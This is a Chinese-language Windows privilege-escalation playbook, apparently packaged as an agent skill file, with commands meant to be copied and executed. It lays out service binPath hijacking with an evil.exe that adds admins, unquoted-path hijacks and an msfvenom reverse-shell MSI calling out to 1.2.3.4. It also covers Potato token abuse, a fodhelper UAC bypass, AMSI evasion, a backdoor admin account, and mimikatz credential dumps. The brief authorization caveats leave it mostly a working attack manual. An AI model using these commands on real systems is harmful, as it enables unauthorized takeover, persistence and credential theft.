---
name: windows-privesc-playbook
description: "Windows 提权实战手册：拿到普通 shell 后按固定顺序找提权点。含信息收集命令、自动化工具参数、服务/计划任务/注册表/令牌/ACL 逐类手打方法、Potato 系利用、UAC 绕过、判定树和常见坑。每条命令可直接复制执行。"
version: 1.0.0
license: MIT
---

> **sec-skills / playbooks** — 提权不是碰运气，是按清单排查。每条查完记结果，别跳。

# Windows 提权 — 操作手册

## 用在哪

拿到一个普通用户 shell（IIS AppPool / 普通域用户 / 服务账户），目标是 SYSTEM 或管理员。

**先决条件**：能执行命令（cmd/powershell）。只有 webshell 也行，但交互式 shell 效率高 10 倍。

## 0. 前置：第一分钟做什么

```cmd
whoami /all
```

一条命令出四样东西：用户、SID、**特权**、**组**。看两处：

1. `SeImpersonatePrivilege` / `SeAssignPrimaryTokenPrivilege` 存在 → 直接走 Potato 系（第 6 节），最快
2. 组里有 `Administrators` 但当前是 filtered token → UAC 绕过（第 7 节）

然后：

```cmd
systeminfo
hostname
whoami /priv
whoami /groups
net user %USERNAME%
net localgroup administrators
```

## 1. 信息收集（5 分钟）

```cmd
:: 补丁情况（决定能不能打内核提权）
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
wmic qfe list brief /format:table
:: 或 PowerShell
Get-HotFix | Sort-Object InstalledOn -Descending | Select-Object -First 10
```

```cmd
:: 网络（找内网可达的其他机器）
ipconfig /all
route print
netstat -ano
arp -a
```

```cmd
:: 用户和组
net user
net localgroup
net localgroup administrators
:: 域信息（如果在域里）
net config workstation
nltest /dsgetdc:%USERDOMAIN%
```

```cmd
:: 服务和自启
sc query state= all | findstr "SERVICE_NAME"
wmic service get name,pathname,startmode,startname
```

```cmd
:: 计划任务
schtasks /query /fo LIST /v
```

## 2. 自动化（先跑这个，省时间）

```powershell
# winPEAS（最全，输出多，重定向到文件慢慢看）
.\winPEASx64.exe > C:\temp\peas.txt 2>&1
# 只看关键项
.\winPEASx64.exe quiet

# PowerUp
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-AllChecks"

# Seatbelt（信息收集）
.\Seatbelt.exe -group=all -full

# SharpUp
.\SharpUp.exe audit
```

winPEAS 输出里优先看标红/标黄的行：`Modifiable Services`、`Unquoted Service Paths`、`AlwaysInstallElevated`、`Token Privileges`。

## 3. 服务类

### 3.1 服务二进制权限（可替换 exe）

```cmd
:: 找当前用户能改的服务 exe
accesschk.exe /accepteula -uwcqv "Users" *
accesschk.exe /accepteula -uwcqv "%USERNAME%" *

:: 或针对单个服务
accesschk.exe /accepteula -uwcqv "Users" "MyService"
```

看到 `SERVICE_ALL_ACCESS` 或 `SERVICE_CHANGE_CONFIG` → 可改：

```cmd
:: 改 binpath 指向自己的程序
sc config MyService binPath= "C:\temp\evil.exe"
sc stop MyService
sc start MyService
```

evil.exe 内容（加管理员）：

```c
// 编译：cl evil.c /Fe:evil.exe  或  gcc -o evil.exe evil.c
#include <stdlib.h>
int main() {
    system("net localgroup administrators %USERNAME% /add");
    return 0;
}
```

### 3.2 未引用服务路径（Unquoted Service Path）

```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\\"
```

路径形如 `C:\Program Files\My App\svc.exe`（含空格、未加引号）→ 可劫持。Windows 按顺序找：

```
C:\Program.exe
C:\Program Files\My.exe
C:\Program Files\My App\svc.exe
```

在可写位置放 `C:\Program Files\My.exe`（有写权限的话）：

```cmd
:: 检查目录是否可写
icacls "C:\Program Files"
:: 可写就放马
copy evil.exe "C:\Program Files\My.exe"
sc stop MyService
sc start MyService
```

### 3.3 服务 DACL（能改配置）

```cmd
:: 用 PowerUp 一把梭
powershell -ep bypass -c "Import-Module .\PowerUp.ps1; Invoke-ServiceAbuse -Name 'MyService' -Command 'net localgroup administrators %USERNAME% /add'"
```

## 4. 计划任务类

```cmd
:: 列出任务及其运行账户和可写性
schtasks /query /fo LIST /v | findstr /C:"TaskName" /C:"Run As User" /C:"Task To Run"

:: 检查任务文件/目录权限
icacls C:\Windows\System32\Tasks\*
```

可改的任务（以 SYSTEM 运行 + 当前用户可写）→ 改它的执行命令为提权命令。

PowerShell 版：

```powershell
$t = Get-ScheduledTask | Where-Object {$_.Principal.UserId -eq "SYSTEM"}
foreach ($x in $t) { $x.TaskPath + $x.TaskName }
```

## 5. 注册表类

### 5.1 AlwaysInstallElevated（经典）

```cmd
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

两个都返回 `0x1` → 用 MSI 提权：

```cmd
:: 生成恶意 msi
msfvenom -p windows/x64/shell_reverse_tcp LHOST=1.2.3.4 LPORT=4444 -f msi -o evil.msi
:: 安装（以 SYSTEM 运行）
msiexec /quiet /qn /i C:\temp\evil.msi
```

### 5.2 自启动项

```cmd
reg query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
reg query HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run
:: 检查这些项的 exe 是否可写
```

### 5.3 映像劫持（IFEO）

```cmd
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /s
:: 如果某个键的 Debugger 可改，指向自己的程序
```

## 6. 令牌类（Potato 系，最快）

有 `SeImpersonatePrivilege` 就能用。IIS/MSSQL 服务账户默认有。

```cmd
whoami /priv | findstr /i "Impersonate"
```

按系统版本选：

| 系统 | 工具 |
|---|---|
| Win7/2008/8/2012 | `JuicyPotato.exe` |
| Win10 1809+/2019 | `PrintSpoofer.exe`（最稳） |
| 通用 + 有网络 | `SweetPotato.exe` / `RoguePotato` |

```cmd
:: PrintSpoofer（Win10/2019）
PrintSpoofer.exe -i -c "cmd /c net localgroup administrators %USERNAME% /add"

:: JuicyPotato（需 CLSID）
JuicyPotato.exe -l 1337 -p c:\windows\system32\cmd.exe -a "/c net localgroup administrators %USERNAME% /add" -t * -c "{CLSID}"

:: SweetPotato
SweetPotato.exe -p C:\Windows\System32\cmd.exe -a "/c net localgroup administrators %USERNAME% /add"
```

CLSID 列表：JuicyPotato 的 GitHub wiki 有各版本对应表，2019 用 `{e60687f7-01a1-40aa-86be-2e4f93ba3e09}` 之类。

## 7. UAC 绕过（管理员组但 filtered token）

```cmd
whoami /groups | findstr /i "Mandatory"
:: Medium Mandatory Level + 组里有 Administrators = 需要 UAC 绕过
```

常用方法（按成功率）：

| 方法 | 适用 |
|---|---|
| `fodhelper.exe` | Win10/11 通用，最稳 |
| `computerdefaults.exe` | Win10/11 |
| `sdclt.exe` | Win10 |
| `eventvwr.exe` | Win7/8 |
| `UACME` 工具集 | 全版本 |

fodhelper 手打：

```cmd
:: 1. 写注册表劫持
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /d "cmd /c net localgroup administrators %USERNAME% /add" /f
reg add "HKCU\Software\Classes\ms-settings\Shell\Open\command" /v DelegateExecute /t REG_SZ /f
:: 2. 触发
fodhelper.exe
:: 3. 清理
reg delete "HKCU\Software\Classes\ms-settings" /f
```

PowerShell 一行：

```powershell
New-Item "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Force
Set-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "(default)" -Value "cmd /c net localgroup administrators $env:USERNAME /add"
New-ItemProperty "HKCU:\Software\Classes\ms-settings\Shell\Open\command" -Name "DelegateExecute" -Value "" -Force
Start-Process fodhelper.exe
```

## 8. 凭据类

```cmd
:: 注册表里的明文密码
reg query HKLM /f password /t REG_SZ /s
reg query HKCU /f password /t REG_SZ /s

:: 无人值守安装文件
dir /s /b C:\unattend.xml C:\sysprep.inf C:\sysprep\sysprep.xml

:: 组策略首选项（GPP，域环境）
findstr /S /I cpassword \\dc\sysvol\*.xml
:: 解出明文用 gpp-decrypt

:: 凭据管理器
cmdkey /list
:: 有保存的凭据就用 runas /savecred
runas /savecred /user:administrator cmd
```

PowerShell 历史里的密码：

```powershell
type $env:APPDATA\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

## 9. 内核提权（最后手段，可能蓝屏）

```cmd
:: 先看补丁，对照提权漏洞
systeminfo
```

按补丁号对照：

| 漏洞 | 补丁 | 工具 |
|---|---|---|
| MS17-010 | KB4013389 | EternalBlue（一般用于横向，不是本地提权） |
| CVE-2021-1732 | KB4601319 | Win10 20H2 本地提权 |
| CVE-2022-21882 | KB5009472 | Win10/11 |
| CVE-2023-21768 | KB5022291 | Win11 |
| PrintNightmare | KB5004945 | 打印服务 |

用 `wesng` 自动对照：

```bash
python3 wes.py systeminfo.txt
```

**警告**：内核提权失败会蓝屏，在关键业务机上先用 `--check` 模式验证。

## 10. 判定树

```
whoami /priv 有 SeImpersonate？
├─ 有 → PrintSpoofer/JuicyPotato，5 分钟到 SYSTEM
└─ 无 → 继续

有 Administrators 组但 Medium 完整性？
├─ 是 → fodhelper UAC 绕过
└─ 否 → 继续

winPEAS 报可写服务？
├─ 有 → 改 binpath / 未引用路径劫持
└─ 无 → 继续

AlwaysInstallElevated 两个都是 1？
├─ 是 → msiexec 装恶意 msi
└─ 否 → 继续

有可写计划任务 / 自启动项？
├─ 有 → 改执行命令
└─ 无 → 继续

补丁很旧？
├─ 是 → wesng 对照内核提权（注意蓝屏风险）
└─ 否 → 找凭据（注册表/GPP/文件），横向到有权限的机器
```

## 11. 常见坑

| 现象 | 原因 | 处理 |
|---|---|---|
| `sc config` 拒绝访问 | 服务 DACL 不对 | accesschk 先确认权限 |
| 未引用路径提权失败 | 目录不可写 | icacls 检查，找真正可写的那层 |
| Potato 报 `COM not found` | CLSID 不匹配系统版本 | 换 PrintSpoofer 或换 CLSID |
| UAC 绕过 reg add 失败 | 注册表被策略锁 | 换 computerdefaults 或 sdclt |
| msiexec 装了没反应 | 只设了一个 AlwaysInstallElevated | HKLM 和 HKCU 都要是 1 |
| 提权后马上掉权限 | 新 shell 没继承 | 用 `runas` 或新开进程 |
| PowerShell 被 AMSI 拦 | 脚本内容被检测 | `-enc` base64 或换 C# 编译 |
| 蓝屏 | 内核提权失败 | 回滚快照，换用户态方法 |

## 12. 收尾

提权成功后先做三件事：

```cmd
:: 1. 确认身份
whoami /all

:: 2. 留一个稳定后门（授权范围内）
net user backup P@ssw0rd123 /add
net localgroup administrators backup /add
:: 或加计划任务

:: 3. 取证：dump 凭据用于横向
:: mimikatz
privilege::debug
sekurlsa::logonpasswords
lsadump::sam
```

报告要素：

1. **起点**：初始账户、权限
2. **提权点**：具体是哪个服务/注册表/令牌，附证据（accesschk 输出、注册表值）
3. **利用命令**：完整可复现
4. **结果**：提到什么权限
5. **修复建议**：针对提权点本身（不是泛泛的"打补丁"）

## 边界

- 内核提权有蓝屏风险，生产环境先用 `--check`
- 加后门账户前确认授权范围包含持久化
- dump 凭据只取证明所需，不批量导出
- 提权后清理自己加的注册表项和文件
